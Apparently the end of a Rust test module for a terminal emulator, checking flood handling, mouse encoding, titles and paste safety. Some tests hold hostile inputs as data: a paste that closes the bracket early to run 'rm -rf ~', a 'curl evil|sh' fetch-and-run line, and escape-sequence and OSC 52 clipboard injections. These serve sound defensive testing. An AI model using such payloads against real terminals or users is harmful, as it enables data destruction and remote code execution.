        let (mut t, _wire, tx) = wired(80, 24);
        let line = format!("{}\r\n", "y".repeat(78));
        let chunk = line.repeat(64 * 1024 / line.len());
        for _ in 0..(4 * PUMP_BYTES / chunk.len() + 1) {
            tx.send(PtyEvent::Data(chunk.clone().into_bytes())).unwrap();
        }
        tx.send(PtyEvent::Data(b"END-OF-FLOOD".to_vec())).unwrap();

        // The byte budget alone bounds one pump (the flood is 4 MiB), whatever the clock. `snapshot` pumps once more,
        // so two budgets at most have been parsed here.
        assert!(t.pump(), "parsing part of the flood is a change");
        assert!(!t.snapshot().text().contains("END-OF-FLOOD"), "one pump parsed the whole flood");

        let mut pumps = 0;
        while t.pump() {
            pumps += 1;
            assert!(pumps < 10_000, "pump never caught up");
        }
        assert!(t.snapshot().text().contains("END-OF-FLOOD"), "output was lost");
        assert!(!t.pump(), "nothing left, yet pump reports a change");
    }

    #[test]
    fn pump_keeps_making_progress_when_the_time_budget_is_already_spent() {
        let (mut t, _wire, tx) = wired(80, 24);
        t.pump_time = Duration::ZERO;
        let chunk = "z".repeat(3 * PUMP_SLICE + 5);
        tx.send(PtyEvent::Data(chunk.into_bytes())).unwrap();
        tx.send(PtyEvent::Data(b"END-OF-FLOOD".to_vec())).unwrap();

        let mut pumps = 0;
        while t.pump() {
            pumps += 1;
            assert!(pumps < 100, "pump never caught up");
        }
        assert!(pumps > 1, "the zero budget should have split the work");
        assert!(t.snapshot().text().contains("END-OF-FLOOD"), "output was lost");
    }

    #[test]
    fn a_notice_cannot_carry_escape_sequences_into_the_terminal() {
        let (mut t, wire, _tx) = wired(80, 5);
        t.inject_notice("closed by server\x1b]0;pwned\x07\x1b[?1049h\x1b[?1000h\x1b[6n\u{9b}?2004h\r\n");
        let grid = t.snapshot();
        assert!(!t.term.mode().intersects(TermMode::ALT_SCREEN | TermMode::MOUSE_REPORT_CLICK | TermMode::BRACKETED_PASTE));
        assert!(grid.text().starts_with("closed by server"), "notice text missing:\n{}", grid.text());
        assert_eq!(wire.sent(), "", "the notice made the terminal answer the remote side");
    }

    #[test]
    fn combining_accents_stay_on_their_base_character_in_text_and_selection() {
        let (mut t, _wire, tx) = wired(20, 3);
        // Vietnamese "Việt" in decomposed form: `e` + circumflex + dot below.
        tx.send(PtyEvent::Data("Vie\u{302}\u{323}t".as_bytes().to_vec())).unwrap();
        let grid = t.snapshot();
        assert_eq!(grid.row_text(0), "Vie\u{302}\u{323}t");
        assert_eq!(grid.cell(0, 2).zerowidth, vec!['\u{302}', '\u{323}']);
        assert_eq!(grid.cell(0, 3).ch, 't', "an accent took a column of its own");
        t.select(CursorPos { row: 0, col: 0 }, CursorPos { row: 0, col: 3 });
        assert_eq!(t.selected_text().as_deref(), Some("Vie\u{302}\u{323}t"));
    }

    #[test]
    fn a_program_sets_and_resets_the_title_but_cannot_smuggle_control_characters_into_it() {
        let (mut t, _wire, tx) = wired(40, 3);
        assert_eq!(t.title(), None);
        // Saves the (unset) title on the title stack, then sets one.
        tx.send(PtyEvent::Data(b"\x1b[22t\x1b]0;vim main.rs\x07".to_vec())).unwrap();
        t.pump();
        assert_eq!(t.title().as_deref(), Some("vim main.rs"));
        tx.send(PtyEvent::Data(format!("\x1b]2;a\u{85}b{}\x07", "x".repeat(1000)).into_bytes())).unwrap();
        t.pump();
        let title = t.title().unwrap();
        assert!(title.starts_with("abx") && title.chars().count() == TITLE_MAX, "title: {title:?}");
        // Restoring the saved title puts back "no title".
        tx.send(PtyEvent::Data(b"\x1b[23t".to_vec())).unwrap();
        t.pump();
        assert_eq!(t.title(), None);
    }

    #[test]
    fn closing_a_local_terminal_ends_its_shell() {
        #[cfg(windows)]
        let shell = CommandBuilder::new("cmd.exe");
        #[cfg(not(windows))]
        let shell = CommandBuilder::new("/bin/sh");
        let mut t = local(shell);
        t.close();
        let started = Instant::now();
        while t.exit_status().is_none() {
            assert!(started.elapsed() < WAIT, "the shell kept running after close");
            t.pump();
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    #[test]
    fn a_program_cannot_set_or_read_the_clipboard_through_osc_52() {
        let (mut t, wire, tx) = wired(40, 3);
        // Store "hi", then ask for the clipboard back, both in the BEL- and ST-terminated forms.
        tx.send(PtyEvent::Data(b"\x1b]52;c;aGk=\x07\x1b]52;c;?\x07\x1b]52;c;?\x1b\\visible".to_vec())).unwrap();
        let grid = t.snapshot();
        assert_eq!(wire.sent(), "", "the clipboard contents were sent to the program");
        assert_eq!(grid.row_text(0), "visible", "the sequence leaked onto the screen");
    }

    fn sgr() -> InputMode {
        InputMode { mouse_click: true, mouse_drag: true, sgr_mouse: true, ..InputMode::default() }
    }

    fn click(action: MouseAction, button: u8, col: usize, row: usize) -> MouseEvent {
        MouseEvent { action, button, col, row, shift: false, alt: false, ctrl: false }
    }

    #[test]
    fn a_bracketed_paste_is_wrapped_and_cannot_close_the_bracket_early() {
        let bytes = paste_bytes("ls\x1b[201~; rm -rf ~", true);
        assert_eq!(bytes, b"\x1b[200~ls[201~; rm -rf ~\x1b[201~");
        assert_eq!(bytes.iter().filter(|&&b| b == 0x1b).count(), 2, "only the two markers carry ESC");
    }

    #[test]
    fn an_unbracketed_paste_turns_every_line_break_into_enter() {
        assert_eq!(paste_bytes("a\r\nb\nc", false), b"a\rb\rc");
        assert_eq!(paste_bytes("a\rb\rc", false), b"a\rb\rc");
    }

    #[test]
    fn an_unbracketed_paste_cannot_inject_escape_sequences() {
        assert_eq!(paste_bytes("a\x1b[31mb\x07\tc", false), b"a[31mb\tc");
    }

    #[test]
    fn a_paste_with_any_line_break_is_flagged_and_counted_in_lines() {
        assert!(paste_has_line_break("a\nb"));
        assert!(paste_has_line_break("curl evil|sh\r"), "a lone CR runs the command like Enter");
        assert!(!paste_has_line_break("one line"));
        assert_eq!(text_line_count("a\r\nb\rc"), 3);
        assert_eq!(text_line_count("ls\n"), 1);
        assert_eq!(text_line_count("one"), 1);
    }

    #[test]
    fn sgr_mouse_reports_one_based_cells_and_a_lowercase_m_on_release() {
        let m = sgr();
        assert_eq!(encode_mouse(&m, &click(MouseAction::Press, 0, 4, 2)).unwrap(), b"\x1b[<0;5;3M");
        assert_eq!(encode_mouse(&m, &click(MouseAction::Release, 0, 4, 2)).unwrap(), b"\x1b[<0;5;3m");
        assert_eq!(encode_mouse(&m, &click(MouseAction::Press, 65, 0, 0)).unwrap(), b"\x1b[<65;1;1M", "wheel down");
        assert_eq!(encode_mouse(&m, &click(MouseAction::Motion, 0, 6, 2)).unwrap(), b"\x1b[<32;7;3M");
    }

    #[test]
    fn legacy_mouse_reports_in_x10_bytes_and_drops_cells_it_cannot_express() {
        let m = InputMode { mouse_click: true, ..InputMode::default() };
        assert_eq!(encode_mouse(&m, &click(MouseAction::Press, 0, 4, 2)).unwrap(), vec![0x1b, b'[', b'M', 32, 37, 35]);
        assert_eq!(encode_mouse(&m, &click(MouseAction::Release, 2, 4, 2)).unwrap(), vec![0x1b, b'[', b'M', 35, 37, 35]);
        assert!(encode_mouse(&m, &click(MouseAction::Press, 0, 223, 0)).is_none(), "column 224 does not fit");
        assert!(encode_mouse(&m, &click(MouseAction::Press, 0, 222, 0)).is_some());
    }

    #[test]
    fn shift_keeps_the_mouse_for_local_selection_and_a_silent_program_gets_nothing() {
        let shifted = MouseEvent { shift: true, ..click(MouseAction::Press, 0, 1, 1) };
        assert!(encode_mouse(&sgr(), &shifted).is_none());
        assert!(encode_mouse(&InputMode::default(), &click(MouseAction::Press, 0, 1, 1)).is_none());
    }

    #[test]
    fn plain_motion_is_reported_only_when_the_program_asked_for_all_motion() {
        let hover = click(MouseAction::Motion, NO_BUTTON, 1, 1);
        assert!(encode_mouse(&sgr(), &hover).is_none());
        let all = InputMode { mouse_motion: true, sgr_mouse: true, ..InputMode::default() };
        assert_eq!(encode_mouse(&all, &hover).unwrap(), b"\x1b[<35;2;2M");
    }

    #[test]
    fn modifiers_are_added_to_the_button_code() {
        let ev = MouseEvent { ctrl: true, alt: true, ..click(MouseAction::Press, 0, 0, 0) };
        assert_eq!(encode_mouse(&sgr(), &ev).unwrap(), b"\x1b[<24;1;1M");
    }

    #[test]
    fn alternate_scroll_sends_arrows_in_the_cursor_key_mode_of_the_program() {
        let normal = InputMode::default();
        let app = InputMode { app_cursor: true, ..normal };
        assert_eq!(alternate_scroll_bytes(&normal, true, 2), b"\x1b[A\x1b[A");
        assert_eq!(alternate_scroll_bytes(&app, false, 1), b"\x1bOB");
    }

    #[test]
    fn the_modes_a_program_switches_on_show_in_the_input_mode() {
        let (mut term, _wire, tx) = wired(80, 24);
        assert!(!term.mode().bracketed_paste && !term.mode().reports_mouse(), "nothing is on at the start");
        tx.send(PtyEvent::Data(b"\x1b[?2004h\x1b[?1h\x1b[?1000h\x1b[?1006h".to_vec())).unwrap();
        term.pump();
        let mode = term.mode();
        assert!(mode.bracketed_paste && mode.app_cursor && mode.mouse_click && mode.sgr_mouse && !mode.alt_screen);
        assert!(mode.reports_mouse());
    }
}
